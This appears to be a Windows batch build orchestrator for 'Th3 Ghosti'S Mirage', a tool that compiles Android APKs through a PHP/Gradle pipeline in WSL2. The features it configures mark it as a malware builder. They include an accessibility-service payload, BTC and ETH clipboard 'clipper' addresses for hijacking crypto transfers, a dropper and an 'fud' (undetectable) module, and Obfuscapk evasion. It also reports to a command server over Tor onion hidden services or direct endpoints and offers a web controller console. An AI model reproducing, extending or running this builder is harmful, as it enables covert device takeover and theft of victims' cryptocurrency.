@echo off
setlocal EnableExtensions EnableDelayedExpansion

set "ROOT_DIR=%~dp0"
if "%ROOT_DIR:~-1%"=="\" set "ROOT_DIR=%ROOT_DIR:~0,-1%"
set "BUILDER_DIR=%ROOT_DIR%\builder-win"
set "WSL_DISTRO=Ubuntu-24.04"

REM Default customizable build configuration
set "MODE=prompt"
set "INSTALL_ONLY=0"
set "SKIP_PREREQS=0"
set "START_SERVER=0"
set "APP_NAME=MirageApp"
set "APP_TAG=mirage"
set "APP_VERSION=2.6"
set "SDK_CODE=549539"
set "SERVER_URL="
set "AES_KEY=RahAjF0XWXw5dlRqr6ckES5wIKnGkLX0"
set "AES_IV=0123456789abcdef"
set "PROXY_HOST=127.0.0.1"
set "PROXY_PORT=9050"
set "HEARTBEAT_SEC=15"
set "AUTO_SYNC=1"
set "FALLBACK_URLS="
set "ETH_CLIP="
set "BTC_CLIP="
set "ENABLE_OBF=0"
set "HIDE_DEBUG=1"
set "HIDE_CIS=0"
set "ADD_WAIT=0"
set "VERBOSE=0"

:parse_args
if "%~1"=="" goto args_done
set "ARG=%~1"
if /I "%ARG%"=="--help" goto show_help
if /I "%ARG%"=="-h" goto show_help
if /I "%ARG%"=="--install-only" (
    set "INSTALL_ONLY=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--skip-prereqs" (
    set "SKIP_PREREQS=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--start-server" (
    set "START_SERVER=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--normal" (
    set "MODE=normal"
    shift
    goto parse_args
)
if /I "%ARG%"=="--tor" (
    set "MODE=tor"
    shift
    goto parse_args
)
if /I "%ARG%"=="--obfuscate" (
    set "ENABLE_OBF=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--no-obf" (
    set "ENABLE_OBF=0"
    shift
    goto parse_args
)
if /I "%ARG%"=="--wait-view" (
    set "ADD_WAIT=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--verbose" (
    set "VERBOSE=1"
    shift
    goto parse_args
)
if /I "%ARG%"=="--mode" (
    set "MODE=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--server" (
    set "SERVER_URL=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--proxy-host" (
    set "PROXY_HOST=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--proxy-port" (
    set "PROXY_PORT=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--name" (
    set "APP_NAME=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--tag" (
    set "APP_TAG=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--version" (
    set "APP_VERSION=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--sdk" (
    set "SDK_CODE=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--key" (
    set "AES_KEY=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--iv" (
    set "AES_IV=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--eth" (
    set "ETH_CLIP=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--btc" (
    set "BTC_CLIP=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--heartbeat" (
    set "HEARTBEAT_SEC=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--auto-sync" (
    set "AUTO_SYNC=%~2"
    shift
    shift
    goto parse_args
)
if /I "%ARG%"=="--fallback" (
    set "FALLBACK_URLS=%~2"
    shift
    shift
    goto parse_args
)
echo [!] Unknown option: %ARG%
goto show_help

:args_done
echo ============================================================================
echo  TH3 GHOSTI'S MIRAGE // WINDOWS BOOTSTRAP ^& BUILD ORCHESTRATOR
echo ============================================================================

if "%INSTALL_ONLY%"=="1" goto after_menu
if not "%MODE%"=="prompt" goto after_menu

echo.
echo  [1] Install Prerequisites + Normal Direct APK Build
echo  [2] Install Prerequisites + Tor Onion APK Build ^(.onion + SOCKS5^)
echo  [3] Install Prerequisites Only ^& Exit
echo  [4] Install Prerequisites + Launch Web Console ^& Endpoint Controller
echo.
set /p "MENU_CHOICE=Select build profile [1-4]: "
if "%MENU_CHOICE%"=="1" set "MODE=normal"
if "%MENU_CHOICE%"=="2" set "MODE=tor"
if "%MENU_CHOICE%"=="3" (
    set "INSTALL_ONLY=1"
    set "MODE=normal"
)
if "%MENU_CHOICE%"=="4" (
    set "INSTALL_ONLY=1"
    set "START_SERVER=1"
    set "MODE=normal"
)
if "%MODE%"=="prompt" set "MODE=normal"
if "%INSTALL_ONLY%"=="1" goto after_menu

set /p "APP_NAME=Application Label [!APP_NAME!]: "
set /p "APP_TAG=Telemetry Tag [!APP_TAG!]: "
set /p "SDK_INPUT=SDK Target ^(549539=Android11-16, 343534=Android10-12, 858822=Android8-9^) [!SDK_CODE!]: "
if not "%SDK_INPUT%"=="" set "SDK_CODE=%SDK_INPUT%"

if /I "%MODE%"=="tor" goto prompt_tor_opts
set /p "SERVER_URL=Endpoint URL [http://10.0.2.2:8443]: "
if "%SERVER_URL%"=="" set "SERVER_URL=http://10.0.2.2:8443"
goto prompt_common_opts

:prompt_tor_opts
set /p "PROXY_HOST=SOCKS5 Proxy Host [!PROXY_HOST!]: "
set /p "PROXY_PORT=SOCKS5 Proxy Port [!PROXY_PORT!]: "

:prompt_common_opts
set /p "HEARTBEAT_SEC=Heartbeat Interval Sec [!HEARTBEAT_SEC!]: "
set /p "ETH_CLIP=Clipper ETH Address ^(optional^): "
set /p "BTC_CLIP=Clipper BTC Address ^(optional^): "
set /p "OBF_INPUT=Enable Obfuscapk hardening? ^(0/1^) [!ENABLE_OBF!]: "
if not "%OBF_INPUT%"=="" set "ENABLE_OBF=%OBF_INPUT%"

:after_menu
if "%SKIP_PREREQS%"=="1" goto after_prereqs

echo.
echo [1/4] Verifying Windows Python dependencies...
where python >nul 2>&1
if errorlevel 1 (
    echo [ERR] Python 3 not found in PATH. Install Python 3.10+ first.
    exit /b 1
)
python -m pip install -r "%BUILDER_DIR%\requirements.txt" --quiet
if errorlevel 1 (
    echo [ERR] Failed to install Windows Python packages from requirements.txt.
    exit /b 1
)

echo [2/4] Checking WSL2 ^(%WSL_DISTRO%^) environment ^& build toolchain...
wsl -d %WSL_DISTRO% -u root -e true >nul 2>&1
if errorlevel 1 (
    echo [ERR] WSL2 distro '%WSL_DISTRO%' is unavailable. Run: wsl --install -d %WSL_DISTRO%
    exit /b 1
)

for /f "usebackq delims=" %%P in (`powershell -NoProfile -Command "('/mnt/' + '%BUILDER_DIR%'.Substring(0,1).ToLower() + '%BUILDER_DIR%'.Substring(2).Replace('\','/'))"`) do set "WSL_BUILDER_DIR=%%P"

wsl -d %WSL_DISTRO% -u root -e bash -c "set -e; MISSING=0; for bin in java php zip unzip zipalign apksigner convert tor; do command -v $bin >/dev/null 2>&1 || MISSING=1; done; if [ $MISSING -eq 1 ]; then apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y openjdk-17-jdk-headless php-cli zip unzip apksigner zipalign imagemagick tor python3-pip; fi; python3 -c 'import Crypto' 2>/dev/null || python3 -m pip install --break-system-packages -q pycryptodome; mkdir -p /var/www/html /home/apk /home/apks/apklist /home/apks/dropperlist /home/Android/Sdk; test -f /home/key.jks || keytool -genkeypair -noprompt -v -keystore /home/key.jks -keyalg RSA -keysize 2048 -validity 15000 -alias my-key-alias -storepass yourpassword -keypass yourpassword -dname 'CN=Mirage, OU=Lab, O=Mirage, L=US, ST=CA, C=US' >/dev/null 2>&1"
if errorlevel 1 (
    echo [ERR] Failed verifying/installing WSL2 toolchain packages.
    exit /b 1
)

echo [3/4] Synchronizing workspace scripts ^& Android modules to WSL2...
wsl -d %WSL_DISTRO% -u root -e bash -c "set -e; sync_dir() { mkdir -p $2; if command -v rsync >/dev/null 2>&1; then rsync -a --modify-window=1 $1/ $2/; else cp -rf $1/. $2/; fi; }; cp -f '%WSL_BUILDER_DIR%/build.php' /var/www/html/build.php; cp -f '%WSL_BUILDER_DIR%/dropper.php' /var/www/html/dropper.php; cp -f '%WSL_BUILDER_DIR%/apktool' /var/www/html/apktool 2>/dev/null || true; cp -f '%WSL_BUILDER_DIR%/apktool_2.6.1.jar' /var/www/html/apktool_2.6.1.jar 2>/dev/null || true; cp -f '%WSL_BUILDER_DIR%/APKProtect.jar' /var/www/html/APKProtect.jar 2>/dev/null || true; cp -f '%WSL_BUILDER_DIR%/changer.py' '%WSL_BUILDER_DIR%/addwaitview.py' '%WSL_BUILDER_DIR%/ch_cis.py' '%WSL_BUILDER_DIR%/ingore_debug.py' /var/www/html/ 2>/dev/null || true; sync_dir '%WSL_BUILDER_DIR%/apk/mmm_34' /home/apk/mmm_34; sync_dir '%WSL_BUILDER_DIR%/apk/mmm_32' /home/apk/mmm_32; sync_dir '%WSL_BUILDER_DIR%/apk/mmm_28' /home/apk/mmm_28; sync_dir '%WSL_BUILDER_DIR%/apk/source' /home/apk/source; sync_dir '%WSL_BUILDER_DIR%/apk/kotlin' /home/apk/kotlin; sync_dir '%WSL_BUILDER_DIR%/apk/fud' /home/apk/fud; sync_dir '%WSL_BUILDER_DIR%/apk/icons' /home/apk/icons; chmod +x /home/apk/mmm_*/gradlew /home/apk/source/gradlew 2>/dev/null || true"
if errorlevel 1 (
    echo [ERR] Failed syncing workspace to WSL2.
    exit /b 1
)

:after_prereqs
if "%INSTALL_ONLY%"=="1" goto install_done

if /I not "%MODE%"=="tor" goto normal_mode_setup

echo [4/4] Configuring WSL Tor Hidden Service ^(.onion:80 -^> 127.0.0.1:8443^)...
wsl -d %WSL_DISTRO% -u root -e bash -c "set -e; if [ -s /var/lib/mirage-tor/tor.pid ]; then kill $(cat /var/lib/mirage-tor/tor.pid) 2>/dev/null || true; rm -f /var/lib/mirage-tor/tor.pid; sleep 0.2; fi; mkdir -p /etc/tor /var/lib/mirage-tor/data /var/lib/mirage-tor/hs && chmod 700 /var/lib/mirage-tor /var/lib/mirage-tor/data /var/lib/mirage-tor/hs; SOCKS_VAL=127.0.0.1:%PROXY_PORT%; if ss -lnt 2>/dev/null | grep -q '127\.0\.0\.1:%PROXY_PORT%\b'; then SOCKS_VAL=0; fi; { echo SocksPort $SOCKS_VAL; echo PidFile /var/lib/mirage-tor/tor.pid; echo DataDirectory /var/lib/mirage-tor/data; echo HiddenServiceDir /var/lib/mirage-tor/hs; echo HiddenServicePort 80 127.0.0.1:8443; } > /etc/tor/mirage_torrc; tor -f /etc/tor/mirage_torrc --RunAsDaemon 1 >/dev/null; for i in $(seq 1 30); do [ -s /var/lib/mirage-tor/hs/hostname ] && break; sleep 0.5; done"
if errorlevel 1 (
    echo [ERR] Failed to start WSL Tor hidden service daemon.
    exit /b 1
)
if not "%SERVER_URL%"=="" goto tor_url_ready
for /f "usebackq delims=" %%O in (`wsl -d %WSL_DISTRO% -u root -e cat /var/lib/mirage-tor/hs/hostname 2^>nul`) do set "ONION_HOST=%%O"
if "%ONION_HOST%"=="" (
    echo [ERR] Tor hidden service hostname was not generated. Pass --server manually.
    exit /b 1
)
set "SERVER_URL=http://%ONION_HOST%:80"

:tor_url_ready
echo [OK] Tor mode target: %SERVER_URL% ^(SOCKS5 %PROXY_HOST%:%PROXY_PORT%^)
goto run_apk_build

:normal_mode_setup
if "%SERVER_URL%"=="" set "SERVER_URL=http://10.0.2.2:8443"
echo [4/4] Normal mode target: %SERVER_URL%

:run_apk_build
set "OBF_ARGS="
if "%ENABLE_OBF%"=="1" set "OBF_ARGS=obsufapk=47 DebugRemoval=10 Goto=11 AssetEncryption=13 LibEncryption=18 ResStringEncryption=21 Reflection=23 RandomManifest=17"
set "EXTRA_ARGS="
if "%HIDE_DEBUG%"=="1" set "EXTRA_ARGS=!EXTRA_ARGS! ignore_debug=3"
if "%HIDE_CIS%"=="1" set "EXTRA_ARGS=!EXTRA_ARGS! ch_cis=4"
if "%ADD_WAIT%"=="1" set "EXTRA_ARGS=!EXTRA_ARGS! addwaitview=2"
if not "%ETH_CLIP%"=="" set "EXTRA_ARGS=!EXTRA_ARGS! ethereumclip=%ETH_CLIP%"
if not "%BTC_CLIP%"=="" set "EXTRA_ARGS=!EXTRA_ARGS! bitcoinclip=%BTC_CLIP%"
if not "%FALLBACK_URLS%"=="" set "EXTRA_ARGS=!EXTRA_ARGS! fallbackurls=%FALLBACK_URLS%"

if not exist "%BUILDER_DIR%\output\apklist" mkdir "%BUILDER_DIR%\output\apklist"
for /f "usebackq delims=" %%W in (`powershell -NoProfile -Command "('/mnt/' + '%BUILDER_DIR%'.Substring(0,1).ToLower() + '%BUILDER_DIR%'.Substring(2).Replace('\','/') + '/output/')"`) do set "WSL_LOG_DIR=%%W"

set "JOB_STAMP=%RANDOM%%RANDOM%"
if "%VERBOSE%"=="1" (
    wsl -d %WSL_DISTRO% -u root -e bash -c "set -e; export TMPDIR=/tmp/bat_job_%JOB_STAMP%; export GRADLE_USER_HOME=/root/.gradle; export JAVA_TOOL_OPTIONS='-Djava.io.tmpdir=/tmp/bat_job_%JOB_STAMP%'; mkdir -p $TMPDIR /home/apks/apklist; cd /var/www/html; php /var/www/html/build.php 'ircserver=%SERVER_URL%' 'keybackend=%AES_KEY%' 'vector=%AES_IV%' 'nameapp=%APP_NAME%' 'accessibilityname=%APP_NAME% Service' 'tag=%APP_TAG%' 'versionapk=%APP_VERSION%' 'sdkmmm=%SDK_CODE%' 'transportmode=%MODE%' 'proxyhost=%PROXY_HOST%' 'proxyport=%PROXY_PORT%' 'heartbeatsec=%HEARTBEAT_SEC%' 'autosync=%AUTO_SYNC%' %OBF_ARGS% %EXTRA_ARGS% 2>&1 | tee '%WSL_LOG_DIR%build_last.log'; rc=${PIPESTATUS[0]}; rm -rf $TMPDIR; exit $rc"
) else (
    echo [+] Compiling APK in WSL2 ^(log: %BUILDER_DIR%\output\build_last.log^)...
    wsl -d %WSL_DISTRO% -u root -e bash -c "set -e; export TMPDIR=/tmp/bat_job_%JOB_STAMP%; export GRADLE_USER_HOME=/root/.gradle; export JAVA_TOOL_OPTIONS='-Djava.io.tmpdir=/tmp/bat_job_%JOB_STAMP%'; mkdir -p $TMPDIR /home/apks/apklist; cd /var/www/html; set +e; php /var/www/html/build.php 'ircserver=%SERVER_URL%' 'keybackend=%AES_KEY%' 'vector=%AES_IV%' 'nameapp=%APP_NAME%' 'accessibilityname=%APP_NAME% Service' 'tag=%APP_TAG%' 'versionapk=%APP_VERSION%' 'sdkmmm=%SDK_CODE%' 'transportmode=%MODE%' 'proxyhost=%PROXY_HOST%' 'proxyport=%PROXY_PORT%' 'heartbeatsec=%HEARTBEAT_SEC%' 'autosync=%AUTO_SYNC%' %OBF_ARGS% %EXTRA_ARGS% > '%WSL_LOG_DIR%build_last.log' 2>&1; rc=$?; rm -rf $TMPDIR; if [ $rc -ne 0 ]; then tail -n 20 '%WSL_LOG_DIR%build_last.log'; fi; exit $rc"
)
if errorlevel 1 (
    echo [ERR] Gradle APK compilation failed. See %BUILDER_DIR%\output\build_last.log
    exit /b 1
)

set "LATEST_WSL_APK="
for /f "usebackq delims=" %%A in (`wsl -d %WSL_DISTRO% -u root -e bash -c "ls -t /home/apks/apklist/*'%APP_NAME%'*.apk 2>/dev/null | head -n 1"`) do set "LATEST_WSL_APK=%%A"
if "%LATEST_WSL_APK%"=="" (
    echo [WARN] Build finished but no matching APK was found under /home/apks/apklist.
    goto check_launch_server
)

for /f "usebackq delims=" %%F in (`wsl -d %WSL_DISTRO% -u root -e basename "%LATEST_WSL_APK%"`) do set "APK_NAME=%%F"
set "WSL_OUT_DIR=%WSL_LOG_DIR%apklist/"
wsl -d %WSL_DISTRO% -u root -e cp -f "%LATEST_WSL_APK%" "%WSL_OUT_DIR%%APK_NAME%"
echo.
echo [BUILD COMPLETE]
echo   WSL Artifact : %LATEST_WSL_APK%
echo   Win Artifact : %BUILDER_DIR%\output\apklist\%APK_NAME%
echo   Transport    : %MODE% ^(%SERVER_URL%^)
goto check_launch_server

:install_done
echo [OK] Prerequisites verified and WSL workspace synchronized.

:check_launch_server
if "%START_SERVER%"=="1" goto launch_server
exit /b 0

:launch_server
echo.
echo [+] Launching Th3 Ghosti'S Mirage Web Console ^(:3001^) + Endpoint ^(:8443^)...
python "%BUILDER_DIR%\app.py"
exit /b %ERRORLEVEL%

:show_help
echo Usage: build.bat [options]
echo   --install-only          Install Windows Python + WSL2 prerequisites and exit
echo   --skip-prereqs          Skip prerequisite verification step
echo   --normal                Select Normal Direct build mode
echo   --tor                   Select Tor Onion build mode ^(.onion + SOCKS5^)
echo   --server URL            Endpoint URL ^(auto-populated from WSL Tor in --tor mode^)
echo   --proxy-host HOST       SOCKS5 proxy host ^(default: 127.0.0.1^)
echo   --proxy-port PORT       SOCKS5 proxy port ^(default: 9050^)
echo   --name LABEL            Application display label ^(default: MirageApp^)
echo   --tag TAG               Telemetry tag ^(default: mirage^)
echo   --version VER           App version string ^(default: 2.6^)
echo   --sdk CODE              SDK target: 549539 ^(Android 11-16^), 343534 ^(10-12^), 858822 ^(8-9^)
echo   --key KEY32             AES key ^(16/24/32 bytes^)
echo   --iv IV16               AES IV ^(16 bytes^)
echo   --heartbeat SEC         Telemetry heartbeat interval in seconds ^(default: 15^)
echo   --auto-sync 0^|1         Enable or disable telemetry auto-sync ^(default: 1^)
echo   --fallback URLS         Semicolon-separated failover endpoint URLs
echo   --eth ADDRESS           Static ETH clipper fallback address
echo   --btc ADDRESS           Static BTC clipper fallback address
echo   --obfuscate / --no-obf  Toggle Obfuscapk hardening pass ^(default: off^)
echo   --verbose               Stream full PHP/Gradle output to console instead of log file
echo   --start-server          Start Waitress console + Endpoint controller after build
exit /b 0
